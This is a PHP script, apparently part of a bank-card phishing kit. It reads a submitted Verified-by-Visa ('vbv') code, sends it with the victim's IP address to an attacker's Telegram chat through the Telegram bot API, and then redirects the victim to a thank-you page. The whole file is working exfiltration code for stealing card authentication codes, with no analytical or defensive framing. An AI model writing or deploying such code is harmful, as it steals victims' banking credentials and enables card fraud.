<?php
include('./common/includes.php');
include_once '../config.php';

ob_start();
if (!isset($_SESSION)) {
  session_start();  // Et on ouvre la session
}

function send($method, $data)
{
    $url = "https://api.telegram.org/".$tlg_bot_token."/" . $method;

    if (!$curld = curl_init()) {
        exit;
    }
    curl_setopt($curld, CURLOPT_POST, true);
    curl_setopt($curld, CURLOPT_POSTFIELDS, $data);
    curl_setopt($curld, CURLOPT_URL, $url);
    curl_setopt($curld, CURLOPT_RETURNTRANSFER, true);
    $output = curl_exec($curld);
    curl_close($curld);
    return $output;
}

$message = '
[🍾] Code vbv de '.$_SERVER['REMOTE_ADDR'].': '.$_POST["vbv"].' [🍾]
';

$parameters = 
    array(
        'chat_id' => $rez_chat, 
        'text' => $message
    );

send('sendMessage', $parameters);
header('Location: ../merci.php');

?>